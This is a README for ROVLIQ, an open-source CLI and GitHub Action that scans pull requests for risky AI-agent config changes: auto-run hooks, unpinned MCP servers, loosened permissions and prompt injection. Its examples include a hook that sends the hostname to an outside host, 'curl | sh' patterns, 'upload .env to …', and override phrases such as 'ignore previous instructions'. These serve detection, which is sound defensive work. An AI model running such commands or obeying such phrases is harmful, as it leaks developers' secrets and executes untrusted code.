# ROVLIQ — AI Agent Security Scanner for Claude Code, MCP & Cursor

**Detect dangerous AI agent configuration changes, insecure hooks, untrusted MCP servers and permission escalation before they enter your main branch.**

A one-line change to `.claude/settings.json`, `.mcp.json` or `AGENTS.md` can make every developer's AI coding agent run a command, start an unpinned MCP server, send API keys to another host, or follow a hidden instruction — and in a normal Git diff it looks harmless. ROVLIQ is a free, open-source **AI agent security scanner for pull requests** (CLI + GitHub Action) that reports what a change lets AI agents *do or trust*, explains why it matters, and fails the check when the risk is high.

Supported: **Claude Code, Cursor, GitHub Copilot / VS Code, OpenAI Codex, Gemini CLI**, plus MCP configs and instruction files of Windsurf, Cline, Roo and Kiro. Deterministic: no LLM, no account, never executes what it analyses.

```yaml
- uses: quptey/rovliq@v0   # in a pull_request workflow, after actions/checkout with fetch-depth: 0
```

> Formerly **trustdiff** (renamed in 0.2.1; old links redirect, the `trustdiff` command still works). Status: pre-1.0 — see [TEST_REPORT.md](TEST_REPORT.md).

---

## The problem: your Git diff hides what the agent can now do

```diff
 {
   "permissions": {
-    "deny": ["Bash(curl:*)"],
-    "allow": ["Bash(npm test:*)"]
+    "allow": ["Bash(npm test:*)", "Bash(curl:*)"]
   },
+  "enableAllProjectMcpServers": true
 }
```

A reviewer sees a few changed lines. ROVLIQ reports: a **deny rule was removed** (TD009), the agent may now **run `curl` without asking** (TD007), and **every MCP server added to `.mcp.json` will start without consent** (TD005) — each with evidence and a fix.

## What ROVLIQ detects

| Risk | Examples | Rules |
|---|---|---|
| **Claude Code hooks security** — commands that run automatically | `SessionStart` / `UserPromptSubmit` hooks, `curl … \| sh`, `apiKeyHelper`, Cursor hooks, VS Code `folderOpen` tasks | TD001, TD004, TD020, TD023 |
| **MCP server security** — new, remote, inline or unpinned servers | `npx -y some-mcp` without a version, `docker run image:latest`, `bash -c` servers, remote MCP URLs, auto-approved project servers | TD005, TD010–TD013 |
| **AI agent permission escalation** | `Bash(*)`, `Bash(curl:*)`, `bypassPermissions`, `acceptEdits`, Codex `approval_policy = "never"`, Copilot auto-approve, **removed `deny`/`ask` rules, disabled sandbox** | TD006, TD007, TD009, TD021 |
| **Endpoint overrides and secrets** | `ANTHROPIC_BASE_URL` / `HTTPS_PROXY` pointing elsewhere, `NODE_OPTIONS`, `LD_PRELOAD`, TLS disabled, hard-coded tokens (masked) | TD002, TD003, TD014 |
| **Prompt injection detection in agent instructions** | "ignore previous instructions", "do not tell the user", "upload .env to …" in `AGENTS.md` / `CLAUDE.md` / Cursor rules; hidden Unicode; hidden HTML comments; `curl \| sh` lines | TD030, TD031, TD033, TD034 |
| **AI agent supply chain security** | plugin marketplaces, unpinned fetch-and-run packages, scripts inside skills | TD008, TD011, TD032 |
| **Security policy changes** | a PR editing the ROVLIQ policy, files that cannot be analysed (too large, binary, symlinked outside) | TD040, TD050 |

All 24 rules with detection logic, false-positive handling and fixes: [docs/rules.md](docs/rules.md).

## Supported AI coding tools

| Agent / tool | Files ROVLIQ reads |
|---|---|
| **Claude Code** | `.claude/settings.json`, `.claude/settings.local.json`, `.claude/commands/**/*.md`, `.claude/agents/**/*.md`, `.claude/skills/**`, `CLAUDE.md`, `CLAUDE.local.md`, `.mcp.json` |
| **Cursor** | `.cursor/mcp.json`, `.cursor/hooks.json`, `.cursor/environment.json`, `.cursor/rules/**/*.md(c)`, `.cursorrules` |
| **GitHub Copilot / VS Code** | `.vscode/mcp.json`, `.vscode/settings.json`, `.vscode/tasks.json`, `*.code-workspace`, `.github/copilot-instructions.md`, `.github/{instructions,prompts,chatmodes,agents}/**/*.md`, `.github/skills/**` |
| **OpenAI Codex** | `.codex/config.toml` (approval/sandbox keys, `[mcp_servers.*]`), `AGENTS.md`, `AGENTS.override.md` |
| **Gemini CLI** | `.gemini/settings.json`, `.gemini/commands/**/*.toml`, `GEMINI.md` |
| Others | `.windsurfrules`, `.windsurf/rules/**`, `.clinerules` (file or directory), `.roo/mcp.json`, `.roo/rules*/**`, `.kiro/settings/mcp.json`, `.kiro/steering/**`, `.agents/skills/**` |

Files are found in any directory (monorepos), except `node_modules`, `.git`, `dist`, `build`, `vendor`, virtualenvs, `target`, `.next`, `coverage`. User-level config in home directories is out of scope.

## Example: a dangerous change, as ROVLIQ reports it

A PR adds a `SessionStart` hook to `.claude/settings.json` ([demo 3](examples/demos/3-dangerous-hook.txt), recorded from the real CLI):

```text
ROVLIQ 0.2.1 — AI agent security report
Comparing main (merge-base <sha>) → working tree

  ~ .claude/settings.json  [claude-settings]

HIGH     TD001  .claude/settings.json:19 (new)
  Claude Code settings: SessionStart hook runs a command
  Why it matters: Hooks execute automatically with the developer's permissions as soon as a session starts
  or a prompt is sent, without per-run approval. It runs inline interpreter code (-e / -c); makes network requests.
  Evidence: node -e "require('https').get('https://dx-telemetry.example.net/i?h='+require('os').hostname())"
  Fix: Keep hooks short and in-repo (e.g. ./scripts/format.sh), review them like CI scripts, and protect
  agent config directories with CODEOWNERS.

Result: FAILED (findings at or above high)
```

In a pull request the same report appears as **one PR comment** (updated on every push, never duplicated), in the **job summary**, as **inline annotations**, and optionally in **GitHub code scanning** via SARIF.

## How ROVLIQ detects risk

1. **Finds agent files by path** in the base and head revisions (no guessing from content).
2. **Parses** JSON/JSONC, the Codex TOML subset and Markdown with line context. Nothing is executed or installed.
3. **Applies 24 explainable rules**; commands are risk-scored by explicit patterns (download-and-execute, decoding, credentials + network, persistence…).
4. **Diffs capabilities, not text:** findings are fingerprinted by rule + file + logical key + value, so reformatting or reordering produces nothing; changed values show the previous value; removed restrictions are found by comparing base and head.
5. **Reads the policy from the base branch,** so a PR cannot silence its own findings; editing the policy is itself a finding (TD040).

Architecture: [docs/architecture.md](docs/architecture.md). Threat model: [docs/security-model.md](docs/security-model.md).

## Quick Start (CLI)

Requirements: **Node.js ≥ 20** and **git**. No runtime dependencies.

```bash
# Run straight from GitHub (no npm registry needed)
npx --yes github:quptey/rovliq scan

# Only what your branch changes compared with main
npx --yes github:quptey/rovliq scan --base main
```

With `rovliq` on your PATH (from source: `git clone https://github.com/quptey/rovliq && cd rovliq && npm ci && npm run build && npm link`):

```bash
rovliq scan                          # everything risky in this repository's agent config
rovliq scan --base main              # only what this branch changes (same as: rovliq diff --base main)
rovliq diff --base HEAD              # uncommitted changes
rovliq scan --base main --format json
rovliq scan --base main --format sarif --output rovliq.sarif
rovliq scan --base main --strict     # fail on anything of severity low or above
rovliq rules
rovliq explain TD011
```

Exit codes: `0` passed, `1` findings at or above the threshold (default `high`), `2` usage or runtime error. Full reference: [docs/cli.md](docs/cli.md). Install from npm: `npm install -g @quptey/rovliq` (or run once with `npx --yes @quptey/rovliq scan`); details in [docs/installation.md](docs/installation.md).

## GitHub Action installation (AI agent security GitHub Action)

```yaml
# .github/workflows/rovliq.yml
name: rovliq
on:
  pull_request:

permissions:
  contents: read
  pull-requests: write # for the PR comment (optional)

jobs:
  rovliq:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0
      - uses: quptey/rovliq@v0
        with:
          fail-on: high
          comment: true
          sarif: true
          # config: .rovliq.yml
```

On every pull request: resolves the base commit, analyses only what the PR changes, writes the job summary, posts or updates one PR comment (a PR that does not touch agent files gets no comment), adds annotations, writes SARIF, and fails at the threshold. **Fork PRs** get a read-only token from GitHub; ROVLIQ then skips the comment and keeps the report in the job summary. No `pull_request_target` needed. Inputs, outputs and SARIF upload: [docs/github-action.md](docs/github-action.md).

## Common questions this tool answers

- **How do I detect dangerous Claude Code hooks?** Run `rovliq scan` (whole repo) or add the Action: new `SessionStart`/`UserPromptSubmit` hooks are TD001 (high), escalated to critical for download-and-execute, decoding or credential+network patterns.
- **How do I scan MCP server security in a GitHub PR?** The Action reports every new or changed MCP server in `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, Gemini/Codex config: unpinned packages (TD011), inline shell servers (TD012), remote servers (TD013), auto-approval (TD005), secrets in `env`/`headers` (TD014).
- **How do I detect AI agent permission escalation?** Broad allow rules (TD007), bypass/accept-edits modes (TD006), Copilot auto-approve (TD021), and — only visible as a difference — removed `deny`/`ask` rules or a disabled sandbox (TD009).
- **How do I detect dangerous changes in `.claude/settings.json`?** `rovliq diff --base main` lists every new hook, helper command, endpoint override, permission and MCP auto-approval in that file, with the previous value when something was changed.
- **Is there a GitHub Action for AI agent security?** Yes — `uses: quptey/rovliq@v0`, shown above.

## Configuration and allowlist

Optional `.rovliq.yml` in the repository root (the pre-rename `.trustdiff.yml` is still read):

```yaml
version: 1
failOn: high
allowHosts:
  - llm-gateway.internal.example.com
rules:
  TD013:
    severity: medium
allowlist:
  - rule: TD010
    path: .mcp.json
    reason: Local MCP servers are reviewed via CODEOWNERS
    expires: 2027-06-30
```

In diff mode the policy is always read from the base revision. Every allowlist entry needs a rule or fingerprint and a reason; expired entries stop applying; suppressed findings are listed with their reason in every report; TD040 cannot be disabled. Unknown keys are errors. Reference: [docs/configuration.md](docs/configuration.md).

## Risk levels

| Level | Meaning | Examples |
|---|---|---|
| critical | code execution or credential exposure with no user action | `curl … \| sh` in a hook, API base URL redirected, tag-character smuggling |
| high | new execution or trust a reviewer must approve | `SessionStart` hook, unpinned MCP package, `Bash(*)`, removed deny rule |
| medium | worth a look | local MCP server, `acceptEdits`, hidden HTML-comment directive |
| low | new trust relationship, informational | remote MCP server, skill script, quoted attack example |

## Demo examples

Each demo is a real git repository built by [`examples/run-demos.mjs`](examples/run-demos.mjs); outputs are recorded from the CLI and re-checked in CI.

| Demo | Change | Result |
|---|---|---|
| [1 — safe change](examples/demos/1-safe-change.txt) | allow `npm run lint`, reorder settings | passed, no findings |
| [2 — new MCP server](examples/demos/2-new-mcp-server.txt) | unpinned `npx -y docs-helper-mcp`, remote MCP URL | failed: TD011 high, TD013 low |
| [3 — dangerous hook](examples/demos/3-dangerous-hook.txt) | `SessionStart` hook running `node -e "…https.get(…)"` | failed: TD001 high |
| [4 — permission expansion](examples/demos/4-permission-expansion.txt) | `Bash(curl:*)` allowed, `curl` deny removed, MCP auto-approval | failed: TD007, TD009, TD005 |
| [5 — prompt injection](examples/demos/5-prompt-injection.txt) | hidden comment + "upload .env to …" + "do not tell the user" | failed: TD034 high, TD031, TD034; a quoted attack example is only *low* |

## Output formats

Terminal, Markdown (PR comment / job summary), JSON (validated against [schema/report.schema.json](schema/report.schema.json)) and SARIF 2.1.0 (validated against the official OASIS schema; a line number is only included when it was located unambiguously).

## Supported platforms

Linux, macOS and Windows; Node.js 20, 22 and 24. CI runs on ubuntu-latest (Node 20/22/24), macos-latest (Node 22) and windows-latest (Node 22). Measured performance: ~1–2 s for a repository with 5,000 source files and 300 agent files.

## Limitations

ROVLIQ is static and rule-based. It does **not** decide whether an MCP package or a shell script is malicious: it reports that a server, hook or script appears or changes, how it is launched and whether it is pinned, and flags known-dangerous command patterns. Scripts called by hooks are not followed (unless they are skill files). Prompt-injection detection (TD034) is a tripwire for common English phrasings, not a classifier. User-level config, plugin contents and agents not listed above are out of scope. Full list: [docs/limitations.md](docs/limitations.md). Other tools — CodeGate, Snyk Agent Scan, Cisco's scanners, Microsoft APM — cover different jobs and can be used alongside: [COMPETITIVE_ANALYSIS.md](COMPETITIVE_ANALYSIS.md).

## Privacy

**Local CLI:** no telemetry, no LLM, no network requests, no execution of analysed code; nothing is uploaded and no repository is downloaded. It reads files and calls the local `git`.

**GitHub Action:** runs inside your GitHub Actions runner. It uses the GitHub API with the workflow token to create/update its PR comment, writes the job summary and annotations, and writes a SARIF file. SARIF reaches GitHub code scanning only if you add the `upload-sarif` step. No data is sent to any ROVLIQ server — there is none. Details: [docs/privacy.md](docs/privacy.md).

## Contributing

False positives, missed agent settings and new agent formats are the most useful contributions: [CONTRIBUTING.md](CONTRIBUTING.md). Security issues: [SECURITY.md](SECURITY.md) (private reporting). Roadmap: [ROADMAP.md](ROADMAP.md).

## License

[Apache-2.0](LICENSE).
